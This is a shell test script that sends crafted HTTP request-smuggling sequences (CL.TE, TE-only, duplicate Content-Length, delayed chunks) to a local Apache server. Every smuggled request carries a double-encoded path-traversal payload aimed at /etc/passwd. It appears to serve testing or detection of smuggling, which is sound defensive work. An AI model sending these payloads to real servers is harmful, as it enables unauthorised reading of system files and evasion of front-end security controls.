#!/bin/bash
set -u
DIR=test_smuggle
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
REQ="$DIR/_req"

# CL.TE smuggling frame: Apache honors Transfer-Encoding, so the request that
# carries both Content-Length and Transfer-Encoding is framed by TE; the CL
# value is what a CL-based front-end would see. Apache answers CL+TE requests
# with Connection: close.
post_clte() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: %s\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT" "$1"; }
# TE-only (no CL): connection persists, so later pipelined requests align 1:1.
post_te_ka() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"; }
g11()  { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
g10close() { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$1" "$PORT"; }
dup_cl() { printf 'POST / HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 0\r\nContent-Length: 4\r\nConnection: keep-alive\r\n\r\n' "$PORT"; }

echo "== 1. Pipelined clean then smuggled =="
: > "$REQ"; g11 / >> "$REQ"; post_clte close >> "$REQ"
pipe_case m1_pipelined_clean_then_smuggled "$REQ" yes

echo "== 2. Smuggled then pipelined clean =="
: > "$REQ"; post_clte close >> "$REQ"; g10close / >> "$REQ"
pipe_case m2_smuggled_then_pipelined_clean "$REQ" yes

echo "== 3. Multi pipelined GETs hiding the malicious fetch =="
: > "$REQ"; g11 / >> "$REQ"; g11 /icons/ >> "$REQ"; post_clte close >> "$REQ"
pipe_case m3_multi_pipelined_gets_hidden_malicious_fetch "$REQ" yes

echo "== 4. CL.CL smuggling in pipelined sequence (Apache rejects dup Content-Length) =="
: > "$REQ"; g11 / >> "$REQ"; dup_cl >> "$REQ"; g11 / >> "$REQ"
pipe_case m4_cl_cl_smuggling_in_pipelined_sequence "$REQ" no

echo "== 5. Delayed pipelined smuggling =="
m5_stream() {
    g11 /
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
    sleep 1
    printf '0\r\n\r\n'
}
stream_case m5_delayed_pipelined_smuggling yes m5_stream

echo "== 6. Mixed benign/malicious response alignment (TE-only keeps the pipeline) =="
: > "$REQ"; g11 / >> "$REQ"; post_te_ka >> "$REQ"; g11 /icons/ >> "$REQ"
pipe_case m6_mixed_benign_malicious_response_alignment "$REQ" yes

rm -f "$REQ"
finish